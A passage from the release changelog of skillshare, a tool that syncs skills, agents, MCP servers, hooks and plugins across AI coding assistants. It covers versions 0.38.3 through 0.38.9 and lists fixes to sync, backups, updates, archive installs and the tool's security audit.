- **Hub and plugins** — global hubs remember local paths across directory changes. Named plugin checks and updates respect the requested target. (#1504, #2148, #1509, #1752)

### Performance

- **Install from config** — batch install records to reduce repeated writes when setting up a project with many skills. (#1771)
- **Large collections** — audits read each metadata file once, bulk uninstalls no longer measure the whole trash, and pruning copies indexes the source once. (#2098, #2118, #2146)

## [0.38.9] - 2026-12-23

### New Features

- **See which projects override a global MCP server** — the dashboard's MCP page counts the projects that change Pi's tool exposure for a global server, lists what each one changes and links to that project's **MCP** tab. Before, you had to open each project. See [Override a global server](https://skillshare.runkids.cc/docs/reference/commands/mcp#override-a-global-server). Refs: #1416, #1417.

### Bug Fixes

#### Commands stop instead of guessing

- **Commands refuse options they do not know** — a mistyped `--dryrun` was skipped, so `push`, `sync`, `pull`, `commit`, `collect`, `backup`, `restore`, `target` and others ran for real. `audit rules reset`, `log --clear`, `hub remove`, `tui` and `completion --install` did the same with `--dry-run`, which they do not have. They now stop with `unknown option` or `unexpected argument` before anything is written. So does an extra name, such as `sync claude`, which synced every target, and an option without its value, such as `restore claude --from`. A script that passes such an argument now fails. See [Common errors](https://skillshare.runkids.cc/docs/troubleshooting/common-errors#unknown-option). Refs: #1619, #1946, #2012, #2043.
- **`log --clear` refuses filters** — `log --clear --cmd sync` looked as if it removed only the sync entries, but emptied the whole log. `--clear` with `--cmd`, `--status` or `--since` is now an error, and so are an unknown `--status` and an invalid `--tail`. Refs: #1758, #2044.
- **Nested Git repositories stop `commit` and `push` in every scope** — a skill you had cloned by hand was pushed as an empty folder while `push` reported success. Both commands now stop and say how to disable the nested repository, and the dashboard can do it for you. Submodules listed in `.gitmodules` are left alone. See [Common errors](https://skillshare.runkids.cc/docs/troubleshooting/common-errors). Refs: #1514, #1574.

#### Sync

- **`sync --force` stops when a backup fails** — it replaced local files even when it could not back them up, and still exited 0. A target whose backup failed now stays unchanged and is reported as failed, the other targets still sync, and the command exits non-zero. Skill targets in a project are never backed up, so `--force` still replaces local files there. Refs: #1987, #2022.
- **`sync --force --json` makes a backup** — with `--json`, local files were replaced without the backup that text output makes. The same backup is now made, also for agents, and a failed one is listed in `warnings`. Refs: #1458, #1508.
- **A sync keeps all of its own backups** — when backing up took longer than a second, the size limit could delete the first backups of a run before `--force` replaced those files. All target backups of one sync now share one snapshot. Refs: #2089.
- **Switching to symlink mode keeps your edits** — it silently dropped files you had edited in the target. `sync` now stops before changing anything and names them. Copy your edits into the source, or run `sync --force` to keep the source's version. See [Changing mode](https://skillshare.runkids.cc/docs/understand/sync-modes#changing-mode). Refs: #1496, #1519, #1524.
- **Leaving symlink mode takes effect for agents and extras** — their target stayed linked to the whole source folder, so include and exclude filters did nothing. The next `sync` now replaces the link with a real folder, and the preview shows the same result. Refs: #1441, #1542, #1601, #1884.
- **Sync refuses a target that is the source itself** — when the source was a link to a tool's own folder, or one folder was inside the other in symlink mode, `sync` or `init` could delete the only copy of your files. That target now stays unchanged, and the message says how to separate the two folders. Refs: #1526, #1535.
- **ForgeCode keeps its settings** — syncing created `~/forge`, and ForgeCode then used that folder instead of `~/.forge`, so your settings, provider and skills seemed to be gone. Skillshare now uses `~/.forge`, and `~/forge` only if it already exists. If this happened to you, nothing was deleted: follow [these steps](https://skillshare.runkids.cc/docs/troubleshooting/common-errors#forge-lost-settings). Refs: #1541, #1560.
- **Copy mode recovers from a failed copy** — one failed copy could leave half a skill in the target, and later syncs took it and the skills copied before it for your own. A skill is now put in place only after a complete copy. Refs: #1970, #2050.
- **Copy mode notices deleted and renamed files** — such a change could go unnoticed, so the old file stayed in the target. Refs: #1431, #1530.
- **Your own agent file stays when a conversion fails** — if a target's `extension` failed for an agent, `sync` deleted the file at that place, also when you had written it yourself. It now removes only what `sync` made. Refs: #1474, #1510.
- **Leftover folders of an interrupted install are ignored** — a hidden `.skillshare-*` folder in the source was synced as a skill, and committed and pushed. Sync and Git commands now ignore it, and `skillshare doctor` lists it with a command to clean it up. Refs: #1531, #1937.
- **Git exclusion lists only what sync delivered** — with `git_exclude` on, your own extras file with the same content as the source, or the extras of another registered project inside the folder, were hidden from `git status` too. Refs: #1489, #1556, #1587.
- **Smaller sync fixes** — `sync --json` gives the reason in `error` when it stops early, `sync agents --dry-run` creates no folders, and the context estimate counts disabled skills that a symlink target still exposes. Refs: #1453, #1482, #1490, #1558, #1630, #1685.

#### Extras and collect

- **`sync extras --force` keeps the file it replaces** — a local rule or command with the name of a synced one was replaced without a copy. The old file now goes into the [file history](https://skillshare.runkids.cc/docs/reference/commands/backup#file-history), where `skillshare backup files` lists and restores it. Refs: #2024, #2047.
- **`extras remove --prune` cleans up any extra** — it worked only in a project, so synced files stayed in the targets. It now removes the links and copies that sync made. Your own files and edited copies stay, and the command names them. See [extras remove](https://skillshare.runkids.cc/docs/reference/commands/extras#extras-remove). Refs: #1624, #1978.
- **`sync extras` shows files it skipped** — when some files in a folder synced, the result hid the ones that need `--force`. Excluded hidden files such as `.editorconfig` now also leave the target. Refs: #1462, #1627, #1709, #1982.
- **A failed `collect` leaves the source as it was** — a copy that failed partway left half a skill in the source, and with `--force` the old one could be lost. The source now changes only after a complete copy. `collect` exits 1 when a target cannot be read or a copy fails, and `--json` names them in `scan_errors` and `failed`. Refs: #1487, #1497, #1523.
- **`collect` leaves disabled skills and agents alone** — one you had disabled was collected again, and `--force` replaced the source's version with it. `diff` and the dashboard no longer offer it either. Refs: #1446, #1590, #2086, #2091.

#### Update and install

- **`update --force` keeps your commits in a tracked repo** — it moved the repo to upstream and dropped commits you had made there, in every repo with `--all`. It now discards only uncommitted changes and merges upstream into your commits. If both changed the same lines, nothing changes and the command names the files. Refs: #1498, #1520.
- **Updating several skills by name keeps your edits** — in global mode, `update a b` or a glob overwrote skills you had edited and ignored `--merge`. Edited skills are now skipped until you add `--merge` or `--force`. Refs: #2026.
- **`update` changes only the skill or agent it installed** — a skill you wrote could be overwritten when an installed one had the same name, a skill deleted upstream could be replaced by another with its name, and two agents with the same file name could get each other's text. Refs: #1486, #1606, #1637, #1941, #2001, #2020.
- **A tracked folder that upstream removed is kept** — `update` reported success, and the next sync removed those skills from your agents. The update is now refused, and the message says how to track the new folder. Refs: #2003, #2053.
- **The preview of `update --all` shows what would be skipped** — it said `would reinstall` for every skill, also those with local edits. With `--json`, names that could not be used are now listed in `warnings`. Refs: #1432, #1626, #1636, #2007.
- **`install -p` keeps your own work** — when the lockfile pointed to another commit, it replaced skills you had edited, reset tracked repos with your own commits, and replaced a skill you wrote that had the name of a remote one. These are now left alone and reported with the reason. `--force` replaces them. Refs: #1512, #1568, #1586, #1919, #1947.
- **Unreadable install records are kept** — if `.metadata.json` could not be read, for example because of leftover conflict markers, `install` replaced it and lost the records of every other skill. Commands now stop and name the file. An old `registry.yaml` is deleted only after its records are moved. Refs: #1644, #1718, #1974, #2019, #2021, #2065.
- **Whole-repository skills stay plain folders** — updating such a skill by name left a `.git` folder in it, so a push sent an empty folder. `install -p --force` now also replaces local edits in such a skill. Refs: #2064.
- **Search installs the skill you picked** — with several results from one repository, another skill with the same name could be installed instead. Refs: #1620, #1788.
- **`install -p --frozen` names a missing local source** — it was reported as a lockfile mismatch. Refs: #1472, #1661.

#### Init and pull

- **Connecting a repo keeps the files it replaces** — `init --remote` overwrote local skills that the repo also had, without naming them. They are now copied to the trash first, and other replaced files go to the file history. If a copy cannot be made, nothing is pulled. See [init](https://skillshare.runkids.cc/docs/reference/commands/init). Refs: #1815, #2023.
- **A failed import leaves no partial skill** — if copying a skill failed halfway during `init`, the suggested `sync --force` replaced your complete skill with the half. A skill is now copied whole or not at all. Refs: #1988, #2051.
- **Several pulls at once no longer undo each other** — when several terminals ran `skillshare pull` at startup, one could put updated files back to their old version. Pulls now wait for each other, for up to a minute. Refs: #1715, #2057.
- **`pull` keeps accepted findings and target choices** — when both machines had changed `.metadata.json`, the merge dropped the ones made on this machine. Refs: #1931, #2054.
- **The "Git root mismatch" error no longer suggests moving `.git`** — following that advice made the next `push` delete or move files on the remote. The error now says to set `git_root` back. Refs: #1515, #1577.

#### Backup and trash

- **Backups keep the links you made** — a target backup left out every link, so restoring it deleted links you had made yourself. Links that do not lead into your source are now saved as links. The files they lead to are not copied. Refs: #1889, #2046.
- **The newest backup is always kept** — after more than 30 days without a new backup, cleanup deleted the only one left. A target that holds only links no longer gets an empty backup that could push out a real one. Refs: #1463, #1614, #1976, #2045.
- **`backup --all` includes agents** — it saved only skills. If one kind fails, the other is still saved. Refs: #1493.
- **Backup and restore failures are reported** — `backup` exited 0 when a target could not be backed up, and `restore agents --dry-run` said "Would restore" when there was no backup. Each now names the problem and exits with an error. Thanks to @MFTTT11. Refs: #1447, #1451, #1470, #1485, #1555, #1559.
- **`restore --all` restores agents and respects the project** — it restored only skills, and with `-p` it changed your global skills instead of the project's agents. Now `-p` restores only the project's agents, and `-g` restores skills and agents. If a target is named like another target's agent backup, such as `claude-agents`, `restore agents claude` stops with an error, because the two backups cannot be told apart. Refs: #1451, #1564.
- **The restore screen says that edits are not compared** — it showed "Same skills as the target now", although a restore could replace an edit. Refs: #2031, #2062.
- **Trash keeps items for the full 7 days** — trash times were read as UTC, so west of UTC items were deleted for good too early. Refs: #1984, #2048.
- **The trash screen keeps to the kind you opened** — after any action, a list opened for skills also showed agents, and emptying the trash deleted them for good. Refs: #1814, #2059.
- **Undo works in more cases** — a skill from a group whose name ends in a date and time could be deleted for good. `trash restore` now also puts back the `.gitignore` line of a tracked repository. Refs: #1464, #1529, #1658, #2070.
- **Uninstalling a folder checks the repositories inside it** — uninstalling a folder above a tracked repository, or using `--all`, moved uncommitted work to the trash without a warning. The folder is now refused until you add `--force`. Refs: #1475, #1528, #1895.
- **Uninstalling a group removes local folders installed into it** — their install record stayed, so the next install brought them back. `removed` in `--json` now names the folder instead of each skill. Refs: #1455, #1633.

#### Hooks, plugins and audit

- **`hooks sync --replace` keeps your own hooks** — it could delete a hook you wrote, or a command you added to the same group. It now replaces only a hook that runs the managed command. A group that also holds your command stays a conflict until you move that command to a group of its own. See [hooks](https://skillshare.runkids.cc/docs/reference/commands/hooks). Refs: #1954, #1972, #2058.
- **Copilot hook files with repeated keys are left alone** — Skillshare could miss a hook you had added there and delete the whole file. Such a file is now refused. Refs: #2042.
- **Codex plugin syncs no longer wait for the whole catalog** — downloading Codex's full plugin catalog could pass the 3-minute limit, so `plugin sync` failed again and again. Adding, syncing, checking, updating and removing now skip it, except for plugins from `openai-curated-remote` or when Codex cannot list its marketplaces one at a time. Thanks to @bellini666 for the report. Refs: #2087, #2088.
- **Audit reports say what was not scanned** — when a scan failed, the Markdown report said `CLEAN` and the SARIF file had no error. Every format now names what was not scanned and why, and the risk is `unknown`. The exit code is still `2`. Refs: #1810, #2055.
- **The audit finds more kinds of secrets** — GitHub OAuth, user and refresh tokens, temporary AWS keys, and more private key formats are now HIGH, so they warn at the default threshold and block under `strict`. Refs: #1419, #1421.

#### Dashboard

- **Ctrl+S and Cmd+S save in the skill editor** — the shortcut also opened the Sync page, and the edit was gone. It now opens the save dialog. Refs: #1699, #1787.
- **The dashboard is readable in a narrow window** — names in lists disappeared, buttons left their boxes and editors shrank to a thin strip. The wide layout is unchanged. Refs: #1423, #1425, #1427, #1429, #1507.
- **A new target in a project keeps its folder** — only its name was saved, so a known tool got its default folder instead of yours, and an unknown one broke `status -p`. A target added before needs its folder set again. Refs: #1981, #2061.
- **Settings and Log show when they cannot load** — Settings showed the defaults as if they were your saved values, and Log said there were no entries. Refs: #1673, #2016.

#### Other fixes

- **A failed save keeps your config** — if saving `config.yaml` stopped part way, for example on a full disk, the file was left empty or cut off. The old file now stays until the new one is complete. Refs: #1971, #2018.
- **Two saves of one memory note no longer overwrite each other** — the second save now reports a conflict. Refs: #1450, #1599.
- **Rescanning leaves projects with their own config alone** — `project add --scan --sync` replaced the skills of a registered checkout that had since got its own project config. Refs: #1489, #1621.
- **Moving skills keeps them enabled or disabled** — moving a disabled skill to the top of the source also disabled others with its name, and moving a folder could enable skills inside it. When several skills would land in one place, every one of them is now refused. `move` also no longer refuses targets that get symlink mode from the global default. Refs: #1430, #1443, #1516, #1527, #1563.
- **Output to `/dev/null` no longer opens a full-screen view** — `skillshare audit >/dev/null` waited forever in a terminal, and in a script it exited `2` although all skills were clean. Refs: #1849, #2060.
- **Lists and log show the right entries** — skills installed from a local folder are listed as local, local agents are counted on targets with an agents extension, and `init -p` and `new` appear in the log. Refs: #1441, #1448, #1600, #1611, #1616.

### Performance

- **The Context page opens at once** — it shows your skills with the last counts and updates them when the session logs are read. Refs: #1525.
- **Faster with many skills and agents** — `list`, `check`, `update`, `diff`, `enable` and `disable` no longer read or write the same files again for every name. Refs: #1437, #1449, #1478, #1518, #1533, #1536, #1537.

## [0.38.8] - 2026-12-20

### New Features

#### Plugins

- **Follow a Claude plugin's release branch** — when a marketplace uses `git-subdir` in the same GitHub repository, discovery shows the repository, folder and ref. Add reads the manifest from that folder. Check and update follow its ref, not the catalog branch. If the branch disappears, the installed copy stays in place. If a new ID would conflict with an existing install, preview shows both IDs. Refs: #1370, #1407.
  ```bash
  skillshare plugin discover Dangerboi/kata-plugin --target claude -g
  skillshare plugin add Dangerboi/kata-plugin --plugin kata-cc --target claude -g --dry-run
  ```
- **Review Codex hooks after installation** — when a successful install or update includes hooks, Skillshare reminds you to review them in Codex with `/hooks`. Refs: #1395, #1400.

#### Audit, MCP and targets

- **See where a flagged metadata address is used** — `skillshare audit --format json` includes `relatedLocations` for same-file uses, such as checking whether a host is in a blocklist. The terminal and dashboard show this context without changing severity or blocking decisions. Refs: #1371, #1404, #1406.
- **Change Pi tool exposure in one project** — on the project's MCP tab, edit a global server's Pi tool exposure. For example, set `exposure: direct` for one project while keeping the connection and credentials global. Refs: #1334, #1393.
- **Sync skills to Crow** — Crow reads the universal skills folder. In a project, run `skillshare target add crow -p`. Refs: #1384, #1385.

### Bug Fixes

- **Portable Windows paths** — saving configuration on Windows now uses forward slashes for home-relative paths, including project folders in `mcp.projects`, and for relative paths in project config. Absolute Windows paths stay unchanged. Refs: #1382, #1387, #1388.
- **MCP settings** — saving changes preserves blank lines between configuration sections. Refs: #1389.
- **Herdr Library** — the In sync list shows up to 150 items per page across groups. Filtering still searches the whole list and returns to page one. Refs: #1372, #1405.

### Performance

- **Install several skills from one repository** — installing a group from config now fetches the selected folders together instead of downloading the entire repository. If a link needs files outside those folders, Skillshare can fall back to the full repository. Refs: #1386, #1394.

## [0.38.7] - 2026-12-18

### New Features

- **Homebrew installs shell completions** — the Homebrew formula now installs completion scripts for Bash, Zsh and Fish, so `skillshare completion <shell> --install` is no longer needed for those shells. A shell that does not load Homebrew completions yet still needs [Homebrew's own setup](https://docs.brew.sh/Shell-Completion). See [completion](https://skillshare.runkids.cc/docs/reference/commands/completion#homebrew). Thanks to @arbourd. Refs: #1344, #1345.
- **The MCP list shows Pi's tool exposure** — how Pi offers a server's tools was visible only after opening the server. The dashboard's MCP list now tags a server whose exposure is not the default, such as `Pi: direct`, and a long server name shortens instead of pushing the buttons out of the card. Refs: #1333, #1356.

### Bug Fixes

#### Security audit

- **Publisher checks run before a skill is kept** — `install`, `update` and `plugin unpack` skipped `publisher-mismatch` and `authority-language`, so a false publisher claim showed up only in a later `audit`, where nothing could accept it. They now run against the repository the skill comes from, and a finding at or above your block threshold stops the install or update. `publisher-mismatch` is HIGH, so it warns at the default threshold and blocks under `strict`. Accepting one with `--force` covers only the claims and the owner you saw. A skill whose `tier-stealth` finding you accepted no longer raises `cross-skill-stealth`. See [Audit engine](https://skillshare.runkids.cc/docs/understand/audit-engine). Refs: #1330, #1360.
- **Links inside brackets and other links are checked** — the audit skipped a link written inside square brackets, such as `[Note: see [docs](url)]`, or inside the text of another link. Both now go through the external-link and missing-file checks, so an `audit` may list links it did not list before. Refs: #1373, #1375.
- **Fewer false positives** — "hitches from Instantiate" no longer counts as a publisher claim, a quoted field such as `path:"keys"` no longer counts as a missing file, and a Rust field such as `root: Option<usize>,` in a code fence is HIGH instead of CRITICAL. Refs: #1320, #1326, #1327, #1330, #1354.

#### Install and update

- **`update` accepts a tracked repo that already has upstream's files** — a file sync such as Syncthing can carry a repo's files to another machine without its `.git`. `update` then refused the repo for uncommitted changes, and only a manual reset or `--force` got past it. When every file matches upstream, nothing is staged and the repo has no commits of its own, `update` now audits the new commit and moves the branch to it without writing a file. Any other refusal lists your own edits first and says why, also with `--all` and `--json`, and `check` shows how many commits such a repo is behind. See [update](https://skillshare.runkids.cc/docs/reference/commands/update). Refs: #1350, #1361.
- **`update --json` names what the audit blocked** — blocked updates were counted in `security_failed`, but most were missing from `items`, so a scheduled job could not tell which skill to look at. Each one now has an item with the status `security_blocked`. A tracked repo that another skillshare process is already updating is `skipped` with the reason, instead of counting as a security failure. Refs: #1369, #1374, #1376.
- **`update --merge` says when it does not apply** — `--merge` was ignored without a word for a tracked repo with uncommitted changes. `update` now names the repo and the reason. Refs: #1350, #1355.
- **GitHub URLs may end in a slash** — `user/repo/` and `github.com/user/repo/` failed as an unrecognized source, and a slash after a longer path stayed in the skill's path or branch. Installing the same skill again from a URL with the slash is skipped like any reinstall. Refs: #1377, #1380.
- **Git errors show the reason** — a failed clone or checkout could bury the reason, such as a Git LFS hint, under progress output. Refs: #1342.

#### Sync

- **Skill listing warnings use the window current models have** — `sync` compared Claude Code and Codex with a 200K context window, so it warned about listings Claude Code shows in full. It now uses 1M for Claude Code, where 1% is 30,000 characters, and 272K for Codex, where 2% is 5,440 tokens. A 200K Claude Code session gets only 6,000 characters and can still hide descriptions without a warning. In the `skill_listing` JSON of `sync` and `analyze`, Claude Code's `unit` is now `chars` instead of `tokens`. See [Skill listing limits](https://skillshare.runkids.cc/docs/reference/commands/sync#skill-listing-limits). Refs: #1367.
- **Project links work through a symlinked or junctioned target folder** — with `.claude` linked to a folder at another depth, `sync` replaced working links on every run, `status` counted synced skills as missing, `diff` reported them as out of date, and turning skills off left their links behind. All of them now read a link from the real folder. On Windows, a target reached through a junction gets absolute links, which work from both paths. Refs: #893, #1351, #1352, #1353.
- **`~` works in a project's source and target paths** — `sources.skills: ~/my-skills` in a project became a folder named `~` inside the project, and sync failed. Refs: #1324, #1325.
- **A skill with an empty `name:` keeps its frontmatter** — copying such a skill under another name wrote `name:value` without the space, which is invalid YAML. Refs: #1368.

#### Hooks

- **Claude Code's `Interrupt` event is known** — a correct `Interrupt` binding was reported as a misspelled event, and the audit did not inspect one bundled with a skill. The dashboard explains that its matcher is the source of the interruption (`user`, `session` or `system`), and asks before it copies a hook to a target that cannot keep its filter. See [hooks](https://skillshare.runkids.cc/docs/reference/commands/hooks). Refs: #1331, #1348.
- **Hook previews mark only hidden secrets** — a plain line that also appeared earlier in the file, such as `fi` or `}`, was shown with a `*`, as if a secret had changed. Refs: #1358.

#### Other fixes

- **No five-second wait in a silent terminal** — every command waited five seconds when the terminal did not answer a question about its background color, as in one a script opens. skillshare now waits at most 300 milliseconds, and does not ask when `SKILLSHARE_THEME` is `light` or `dark`. See [Environment variables](https://skillshare.runkids.cc/docs/reference/appendix/environment-variables). Refs: #1321, #1322.
- **`skillshare log` survives a damaged line** — a log line cut short by an interrupted write made `log` and the dashboard's log page hang forever. Such lines are now skipped. Refs: #1362.
- **A project's Pi page names inherited plugins** — the Extensions page of `<project>@pi` showed an installation path instead of the plugin's name. Refs: #1365, #1366.
- **The update check runs once a day** — on the latest version, the cached result was thrown away on every run and fetched again. Refs: #1359.
- **Hub index descriptions drop the key in any casing** — `DESCRIPTION: text` kept the key in the description, and one that starts with "Description:" lost that word. Refs: #1363.

## [0.38.6] - 2026-12-12

### New Features

#### Install

- **Skills from HTTPS archives** — `skillshare install` takes a URL whose path ends in `.zip`, `.tar`, `.tar.gz` or `.tgz`, for publishers that ship skills as a download instead of a Git repository. The downloaded bytes decide the format, so a mislabelled URL still installs. The archive goes through the usual skill discovery, selection (`-s`, `--name`, `--into`) and security audit; unsafe paths, links, devices and `.git` entries are refused, and downloads are limited to 10 MiB and extraction to 25 MiB and 1,000 entries, which `SKILLSHARE_ARCHIVE_DOWNLOAD_MAX_BYTES`, `SKILLSHARE_ARCHIVE_EXTRACT_MAX_BYTES` and `SKILLSHARE_ARCHIVE_EXTRACT_MAX_FILES` raise. Metadata records the URL, the member as `#skill=<path>` and a hash of the files installed, so `check` and `update` report an update only when that skill's own files change, not when the archive is repacked or another member changes.

  ```bash
  skillshare install https://host/pack.zip -s brief --into legal
  skillshare install https://host/release-1.2.0.tar.gz
  ```

  A URL with a query, such as a signed download link, can carry a token, so it is never written to metadata or project config: the skill installs as an unmanaged copy with a warning, `check` and `update` skip it, and the dashboard will not save it as a skill's source. Archive sources install skills only, without Git tracking or refs. See [install](https://skillshare.runkids.cc/docs/reference/commands/install#https-zip-archives). Refs: #883, #885, #1314, #1315, #1316.

#### Muse Code

- **Plugins in Muse accounts** — Muse keeps installed plugins under `$XDG_DATA_HOME/muse`, which an account's `config_dir` does not cover, so 0.38.5 left Muse accounts off the plugin targets. A Muse account now takes `data_dir`, the folder its Muse reads as `$XDG_DATA_HOME/muse`, and becomes a plugin target; Skillshare runs `muse` for it with `XDG_CONFIG_HOME` and `XDG_DATA_HOME` set to the folders above `config_dir` and `data_dir`. An account without `data_dir` still gets no plugins, and its target page in the dashboard says why. When `XDG_DATA_HOME` in your shell points at an account's store, the plain `muse` target is blocked, so neither replaces the other's plugins.

  ```bash
  skillshare target add muse-work --agent muse --config-dir ~/.muse-work/muse --data-dir ~/.local/share/muse-work/muse
  ```

  See [plugin](https://skillshare.runkids.cc/docs/reference/commands/plugin#accounts). Refs: #1307, #1312.

### Bug Fixes

- **`mcp check --live` reads every page of a tool list** — the live probe stopped after 50 pages of `tools/list` and pinned what it had as the complete list, so tools past page 50 were never compared, though an Agent still reads them. The probe now reads until the list ends, within its time limit. A server that sends the same page cursor twice, or is still paging when the time limit runs out, fails with that reason, nothing is pinned, and an earlier baseline stays as it was; `--timeout` gives a long list more time. For servers on MCP 2026-07-28, an empty `nextCursor` is followed as that version requires instead of ending the list after the first page. In the dashboard's tool picker these failures say the list never ended instead of asking you to check the server's URL or command. See [mcp](https://skillshare.runkids.cc/docs/reference/commands/mcp). Refs: #1317, #1318.

## [0.38.5] - 2026-12-11

### New Features

#### Muse Code

- **Hooks sync to Muse Code** — a `muse` hooks binding writes Muse's matcher-group shape to `$XDG_CONFIG_HOME/muse/settings.json` (default `~/.config/muse/settings.json`), to `.muse/hooks.json` in a project, and to `<config_dir>/settings.json` for a Muse account. The settings file also holds MCP servers and Muse's own `hooks.state`, so sync keeps every other member as it is and adds the `"schema_version": 1` Muse requires when the file lacks it. Muse skips a handler with a field it does not list and ignores a whole file when a field has the wrong type, so a binding with any other field is refused. `hooks list` shows the file `managed_hooks_path` names as left as is. In the dashboard, copying a Gemini `BeforeModel`/`AfterModel` binding maps it to `PreLLMCall`/`PostLLMCall`. See [hooks](https://skillshare.runkids.cc/docs/reference/commands/hooks). Refs: #1308, #1310.
- **Plugins install in Muse Code** — the `muse` plugin target installs the reviewed snapshot with `muse plugins install`, imports plugins Muse already has, and removes with `muse plugins remove`, keeping the plugin's data. Skillshare picks the manifest Muse reads (an Agent Plugins root `plugin.json`, `.muse-plugin`, `.claude-plugin`, then `.codex-plugin`) and offers a Claude or Codex package only when it has something Muse runs. A plugin you disabled in Muse stays disabled after an update, `manage` or a source change, and a plugin of the same name you installed from your own folder is never replaced or removed. Skillshare never runs `muse plugins approve`, so a plugin's hooks, MCP servers and agent definitions stay off until you approve them. Muse plugins are global only, and Muse accounts are not plugin targets yet.

  ```bash
  skillshare plugin add ./my-plugin --target muse -g
  muse plugins approve my-plugin   # when you want its hooks or MCP servers on
  ```

  See [plugin](https://skillshare.runkids.cc/docs/reference/commands/plugin). Refs: #1307, #1311.
- **A Muse target can be a second config directory** — Muse reads only `$XDG_CONFIG_HOME/muse`, so a second Muse home means starting Muse with another `XDG_CONFIG_HOME`. A target with `agent: muse` and a `config_dir` ending in `muse`, such as `~/.muse-work/muse`, now gets skills, agents and MCP servers in that folder; the add dialog suggests that path. See [Target configuration](https://skillshare.runkids.cc/docs/reference/targets/configuration). Refs: #1309.

### Bug Fixes

- **Muse MCP servers are written under `mcpServers`** — Muse turns MCP off for a `settings.json` that has both `mcpServers` and the older `mcp_servers`, and Skillshare wrote `mcp_servers`, so on a file where `muse mcp add` had written `mcpServers`, every MCP server stopped working. Sync now moves the entries it wrote into `mcpServers` and drops the old key once it is empty; a file that uses `mcp_servers` alone keeps it. Bearer-token and `fromEnv` headers are refused for Muse, which expands `${VAR}` only in `env`. See [mcp](https://skillshare.runkids.cc/docs/reference/commands/mcp). Refs: #1306.
- **The resource list's targets column follows the window** — the column was a fixed width that showed at most four logos, so a narrow window squeezed the name and a wide one still showed "+1". It now takes a share of the list width, keeps four logos until the name would get narrow, and hides the source column before it squeezes the name.

## [0.38.4] - 2026-12-10

### New Features

#### Dashboard

- **Project targets stand apart on the Sync page** — a project's target is named `<project>@<tool>`, but the Sync page showed only each target's logo, so `web@claude` looked the same as the global `claude`. Each change now lists the logos of the global targets it goes to, then a pill behind a folder icon that holds the project targets; it draws each tool once and, when several projects get the change, shows how many. Hovering either side names its targets, project by project. The target filter groups the targets under Global and each project, and picking Global or a project narrows the list to it without changing what **Sync** writes. MCP and hooks changes written into a project folder count as that project's, even for a project that syncs no skills; a folder skillshare does not manage shows its folder name, with parent folders added when two would share a name, such as `client-a/web`. See [Web dashboard](https://skillshare.runkids.cc/docs/reference/commands/ui). Refs: #1297.

### Bug Fixes

- **Pi 1.8 MCP entries keep starting** — Pi 1.8 starts an MCP command as one executable on Windows too, so a command such as `npx -y foo` no longer started. MCP import and the TUI editor now move the arguments into `args`, with a warning on import, and keep a command whose first word is a path or a shell variable, or that has quotes, as written. Pasted JSON that names Pi 1.8's `mcp.json` schema is read as Pi's format instead of Claude's, and a server with `oauth.clientRegistration: "auto"`, Pi's default since 1.5, can be saved again. See [mcp](https://skillshare.runkids.cc/docs/reference/commands/mcp). Refs: #1293.
- **`analyze` counts moved Pi sessions** — `analyze` read Pi's usage only under its agent folder's `sessions/`. Sessions moved with `PI_CODING_AGENT_SESSION_DIR`, or with an absolute or `~` `sessionDir` in Pi's global settings, now count too, once, even when several Pi accounts share the folder. See [Environment variables](https://skillshare.runkids.cc/docs/reference/appendix/environment-variables). Refs: #1293.
- **A project saves with skills and agents both off** — turning off the only enabled resource on a project's Skills or Agents tab greyed out **Save** with no explanation, though `skillshare project edit --no-skills --no-agents` already accepts it: the project keeps its extras, MCP and hooks. Its **Analyze context** link now shows only while skills are on. Refs: #1295.
- **Group names stay on one line** — a tracked repo's group heading on the Skills list wrapped its name onto two lines while the origin beside it still had room. The origin and counts now shorten first, and the name only when nothing else is left; an extra's name on the Extras list stays on one line the same way. Refs: #1295.

## [0.38.3] - 2026-12-09

### New Features

#### Backup

- **Dashboard and MCP edits keep the old skill file** — saving a skill or agent file in the dashboard editor, changing skills' targets in the dashboard, or editing over MCP `apply_skill_edit` rewrote the file in your source without keeping what was there. With merge or symlink targets a bad save reached every agent at once, and only Git could bring it back. These writes now save the replaced file in the file history first, the same history instruction files and memory notes already use, so `skillshare backup files restore` or **Settings > Backup > Files** brings it back. If the backup fails, the write fails too. The history keeps ten versions per file and does not store an identical copy twice. See [File history](https://skillshare.runkids.cc/docs/reference/commands/backup#file-history). Thanks to @salmonumbrella for the request. Refs: #1283, #1287.

#### Targets

- **OpenCode, Kilo Code, Goose and Crush follow their own folder variables** — each of these tools reads a variable of its own that moves its global folder ahead of `XDG_CONFIG_HOME`, so with it set skillshare synced to a folder the tool no longer read. The targets now follow an absolute `OPENCODE_CONFIG_DIR`, `KILO_CONFIG_DIR`, `GOOSE_PATH_ROOT` or `CRUSH_SKILLS_DIR` the way the tool does: OpenCode moves everything, Kilo Code only its `AGENTS.md`, and Goose its hints and config folder on every platform, MCP `config.yaml` included. Crush's `global_skills_paths` replaces its default skills folders, so skillshare reads it from the `crush.json` files Crush always loads and from its global crushrc and plugins, which it parses and never runs. A relative value is not followed, as the tools ignore it too. `init`, `target add` and the dashboard save a default the variable moved as the default, so the target keeps following it; a path already in `config.yaml` stays as written. See [Environment variables](https://skillshare.runkids.cc/docs/reference/appendix/environment-variables). Refs: #1279, #1285.

#### Dashboard

- **The Sync page says what it leaves alone in one line each** — after a sync, the page kept a Skills checkbox even when Skills had nothing left to sync. A part now shows its checkbox only while unchecking it would change the run; a part already left out keeps it so you can turn it back on. In the "won't change" list, each row says what happened in one line: which target holds items missing from the source, naming them when there are three or fewer, and how many skills or agents an ignore file skips, with the folder they come from. The rows link to the collect dialog and to the ignore file in Config, which lists the skipped names next to their rules. The context budget warning reads as a plain row instead of a tinted block. Refs: #1282.

### Bug Fixes

- **Overlapping skill folders are explained, with the fix** — after a Git pull the dashboard showed "computer-use: symlink to external location (...), kept" and "Skill path overlap across 2 target(s)", and neither said what happened or what to do. A live link another tool put in a target folder now counts as that tool's, like a folder you made, so sync keeps it without a warning; links skillshare synced before and broken links still warn. The overlap notice moves to the Sync page and names which target also reads which folder and the skills it loads from there, and when turning off that target's skill sync loses nothing, it says so with a button to the target. Health Check shows the same in the dashboard's language, and `skillshare doctor` suggests `skillshare target <name> --skills=false` in that case. The Git page no longer shows the notice after a pull. See [doctor](https://skillshare.runkids.cc/docs/reference/commands/doctor). Refs: #1291.
- **The Herdr panel goes beside the sheet-tabs tab bar** — Herdr's current layout draws its tab bar with the sheet-tabs mod, and skillshare looked only for the older tabs block, so `plugin add --place` refused the layout and the panel had to be placed by hand. Placement now accepts either tab bar, and beside sheet-tabs the toggle is drawn like that bar's panel buttons, so it lines up with Files and Changes. Thanks to @horobryh22 for the report. Refs: #1288, #1289.
